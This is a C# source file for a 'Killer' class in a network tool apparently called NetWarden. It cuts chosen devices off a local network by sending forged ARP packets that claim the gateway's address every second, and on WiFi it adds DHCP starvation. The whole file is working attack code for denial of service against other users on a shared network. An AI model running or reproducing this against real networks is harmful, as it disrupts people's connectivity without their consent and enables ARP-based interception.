using NetWarden.Core.Models;
using PacketDotNet;
using SharpPcap.LibPcap;

namespace NetWarden.Core.Services;

/// <summary>
/// Performs the "cutting" of devices. Implements the Hybrid Approach:
///
///   * Strategy 1 (always on): continuous ARP flooding/spoofing of each
///     targeted client, which is effective on wired/Ethernet links.
///   * Strategy 2 (WiFi only): when the active link is detected as WiFi, a
///     <see cref="DhcpStarver"/> is engaged in parallel because ARP spoofing
///     alone is unreliable over 802.11.
///
/// The DHCP starvation runs while at least one client is cut and the link is
/// WiFi; it is stopped automatically once all clients are restored.
/// </summary>
internal class Killer : IDisposable
{
    private Scanner _scanner;
    private DeviceManager _deviceManager;
    private LibPcapLiveDevice _device;
    private CancellationTokenSource _cancellationTokenSource;
    private DhcpStarver _dhcpStarver;

    public Killer(Scanner scanner, DeviceManager deviceManager)
    {
        _scanner = scanner;
        _deviceManager = deviceManager;
        _device = _deviceManager.CreateDevice();
        _dhcpStarver = new DhcpStarver(deviceManager);
        _cancellationTokenSource = new CancellationTokenSource();

        // Classify the active adapter once at startup so the hybrid logic and
        // the GUI indicator have a value to work with.
        NetworkTypeDetector.Detect(_deviceManager.GetDevice());

        StartKillerJob();
    }

    public void Kill(Client victim)
    {
        var hasClient = _scanner.GetClients().TryGetValue(victim.Mac.ToString(), out Client? client);
        if (!hasClient) return;
        if (client!.IsLocalDevice() || client.IsGateway() || client.IsKilled) return;
        client!.IsKilled = true;

        UpdateHybridMode();
    }

    public void UnKill(Client victim)
    {
        var hasClient = _scanner.GetClients().TryGetValue(victim.Mac.ToString(), out Client? client);
        if (!hasClient) return;
        client!.IsKilled = false;

        UpdateHybridMode();
    }

    public void UnKillAll()
    {
        foreach (var client in _scanner.GetClients())
        {
            if (client.Value.IsKilled)
            {
                client.Value.IsKilled = false;
            }
        }

        UpdateHybridMode();
    }

    /// <summary>
    /// Enables or disables the DHCP-starvation fallback based on the current
    /// link type and whether any clients are presently cut.
    /// </summary>
    private void UpdateHybridMode()
    {
        try
        {
            bool anyKilled = _scanner.GetClients().Values.Any(c => c.IsKilled);

            if (NetworkTypeDetector.ShouldUseDhcpStarvation && anyKilled)
            {
                _dhcpStarver.Start();
            }
            else
            {
                _dhcpStarver.Stop();
            }
        }
        catch { }
    }

    private void SpoofTarget(Client client)
    {
        var arpPacket = new ArpPacket(ArpOperation.Request,
                    targetHardwareAddress: client.Mac,
                    targetProtocolAddress: client.Ip,
                    senderHardwareAddress: HostInfo.HostMac,
                    senderProtocolAddress: HostInfo.GatewayIp);

        var etherPacket = new EthernetPacket(
            sourceHardwareAddress: HostInfo.HostMac,
            destinationHardwareAddress: client.Mac,
            EthernetType.Arp)
        {
            PayloadPacket = arpPacket
        };
        _device.SendPacket(etherPacket.Bytes);
    }

    private void StartKillerJob()
    {
        Task.Run(async () =>
        {
            while (!_cancellationTokenSource.Token.IsCancellationRequested)
            {
                try
                {
                    foreach (var client in _scanner.GetClients())
                    {
                        if (client.Value.IsKilled)
                        {
                            SpoofTarget(client.Value);
                        }
                    }
                }
                catch { }
                await Task.Delay(1000);
            }
        });
    }

    public void Dispose()
    {
        GC.SuppressFinalize(this);

        UnKillAll();
        _dhcpStarver.Dispose();
        _cancellationTokenSource.Cancel();
        _device.Dispose();
    }
}
